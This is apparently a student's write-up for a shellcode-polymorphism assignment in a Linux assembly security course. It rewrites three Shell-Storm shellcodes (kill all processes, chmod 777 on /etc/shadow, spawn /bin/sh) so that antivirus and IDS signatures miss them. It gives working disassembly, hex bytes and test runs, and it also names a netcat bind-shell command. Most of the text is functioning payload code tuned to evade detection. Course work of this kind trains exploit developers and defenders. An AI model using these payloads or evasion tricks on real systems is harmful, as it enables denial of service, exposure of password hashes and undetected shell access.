# Assignment #6: Polymorphism
## Assignment
* Take up 3 shellcodes from Shell-Storm and create polymorphic versions of them to beat pattern matching.
* The polymorphic versions cannot be larger 150% of the existing shellcode
* Bonus points for making it shorter in length than original

## Strategy
Polymorphism is a strategy to beat AV and IDS pattern matching by modifying the shellcode "look", but not its function. This can be done for example with:
* Replacing push instructions with mov instructions and align the esp manually
* Building string values with logical or arithmetical operations
* Use different instructions to zero out an register
* Change the order of instructions
* ...

Our first selected shellcode from Shell-Storm was the [nc -lvve/bin/sh -p13377](http://shell-storm.org/shellcode/files/shellcode-804.php) shellcode, but the -e option of netcat is not available on our system:

```
sebi@slae:~$ nc -lvve/bin/sh -p13377
nc: invalid option -- 'e'
This is nc from the netcat-openbsd package. An alternative nc is available
in the netcat-traditional package.
usage: nc [-46bCDdhjklnrStUuvZz] [-I length] [-i interval] [-O length]
	  [-P proxy_username] [-p source_port] [-q seconds] [-s source]
	  [-T toskeyword] [-V rtable] [-w timeout] [-X proxy_protocol]
	  [-x proxy_address[:port]] [destination] [port]
```
Installing the traditional netcat is of course possible, but would not be realistic. So we skip this shellcode and select the following:

* [kill all processes](http://shell-storm.org/shellcode/files/shellcode-212.php)
* [chmod /etc/shadow](http://shell-storm.org/shellcode/files/shellcode-590.php)
* [/bin/sh](http://shell-storm.org/shellcode/files/shellcode-517.php)


## Polymorphic Version of "kill all" shellcode
We take the 11 byte original [kill all](http://shell-storm.org/shellcode/files/shellcode-212.php) shellcode and apply the following modifications:

* Changing the way of populating registers from push-pop to zero and add/dec.
* Changing the order of the register population

![two versions of killall shellcode](images/06_polymorphism/killall.png)

With this changes we have an shellcode witthout nullbytes and no same immediates which should not be detectable. It has a size of 15 bytes which is under the the limit of 11*1,5=16,5 bytes:

```asm
sebi@slae:~/06_polymorphism$ objdump -d killall_poly -M intel

killall_poly:     file format elf32-i386


Disassembly of section .text:

08048060 <_start>:
 8048060:	89 d8                	mov    eax,ebx
 8048062:	31 d8                	xor    eax,ebx
 8048064:	4b                   	dec    ebx
 8048065:	b0 0a                	mov    al,0xa
 8048067:	01 d8                	add    eax,ebx
 8048069:	89 c1                	mov    ecx,eax
 804806b:	04 1c                	add    al,0x1c
 804806d:	cd 80                	int    0x80
```

Let's test it:

```
sebi@slae:~/06_polymorphism$ nasm -f elf32 -o killall_poly.o killall_poly.asm
sebi@slae:~/06_polymorphism$ ld -o killall_poly killall_poly.o
sebi@slae:~/06_polymorphism$ ./killall_poly 
Connection to slae closed by remote host.
Connection to slae closed.
root@nitrogen:~# 
```

All ssh session to this host crashed by executing the shellcode. It works :).


## Polymorphic Version of "chmod" shellcode
We take the original 33 shellcode bytes from the [chmod](http://shell-storm.org/shellcode/files/shellcode-590.php) shellcode and pipe it into ndisasm:

```asm
sebi@slae:~$ echo -ne "\x31\xc0\x50\xb0\x0f\x68\x61\x64\x6f\x77\x68\x63\x2f\x73\x68\x68\x2f\x2f\x65\x74\x89\xe3\x31\xc9\x66\xb9\xff\x01\xcd\x80\x40\xcd\x80" | ndisasm -u -
00000000  31C0              xor eax,eax
00000002  50                push eax
00000003  B00F              mov al,0xf
00000005  6861646F77        push dword 0x776f6461
0000000A  68632F7368        push dword 0x68732f63
0000000F  682F2F6574        push dword 0x74652f2f
00000014  89E3              mov ebx,esp
00000016  31C9              xor ecx,ecx
00000018  66B9FF01          mov cx,0x1ff
0000001C  CD80              int 0x80
0000001E  40                inc eax
0000001F  CD80              int 0x80
```

Initially it stands out that a nullword and a string is pushed to stack. The decoded string is "//etc/shadow", followed by 4 nullbytes. We will compress it into "/etc/shadow\0" and compose this string with AND and ADD instructions. The chmod value (777) is also calculated with add:

![two versions of chmod shellcode](images/06_polymorphism/chmod.png)

Exchanging all push instructions with mov instructions is also but possible but raises the shellcode size over the limit of 33*1,5=49,5 bytes. This version has 41 bytes:

```asm
sebi@slae:~/06_polymorphism$ objdump -d chmod_poly -M intel

chmod_poly:     file format elf32-i386


Disassembly of section .text:

08048060 <_start>:
 8048060:	b8 ff ff ff 01       	mov    eax,0x1ffffff
 8048065:	25 64 6f 77 02       	and    eax,0x2776f64
 804806a:	50                   	push   eax
 804806b:	05 cb 03 f1 60       	add    eax,0x60f103cb
 8048070:	50                   	push   eax
 8048071:	05 e0 8c 97 9e       	add    eax,0x9e978ce0
 8048076:	68 2f 65 74 63       	push   0x6374652f
 804807b:	89 e3                	mov    ebx,esp
 804807d:	89 c1                	mov    ecx,eax
 804807f:	66 81 c1 f0 01       	add    cx,0x1f0
 8048084:	cd 80                	int    0x80
 8048086:	40                   	inc    eax
 8048087:	cd 80                	int    0x80
```

We test the shellcode (as root):
```
root@slae:~/06_polymorphism# ls -l /etc/shadow
-rw------- 1 root shadow 942 Aug 18 12:32 /etc/shadow
root@slae:~/06_polymorphism# ./chmod_poly 
root@slae:~/06_polymorphism# ls -l /etc/shadow
-rwxrwxrwx 1 root shadow 942 Aug 18 12:32 /etc/shadow
```

It works as expected :).

## Polymorphic Version of "/bin/sh" shellcode
We take the 21 byte [/bin/sh](http://shell-storm.org/shellcode/files/shellcode-517.php) shellcode, which uses execve to execute "/bin//sh". We replace the push instructions for this string with MOV instructions and change the order. Additionally the zero out of eax and ecx is changed:

![two versions of sh shellcode](images/06_polymorphism/sh.png)

Objdump reveals a size of 30 bytes which is under the limit of 21*1,5=31,5 bytes. Let's test it:

```
sebi@slae:~/06_polymorphism$ nasm -f elf32 -o sh_poly.o sh_poly.asm 
sebi@slae:~/06_polymorphism$ ld -o sh_poly sh_poly.o
sebi@slae:~/06_polymorphism$ ./sh_poly 
$ date
Sun Aug 26 13:43:14 CEST 2018
$ 
```

Works as expected :).

All files can found in the [repository](https://github.com/blauerbatzen/SLAE/tree/master/06_polymorphism).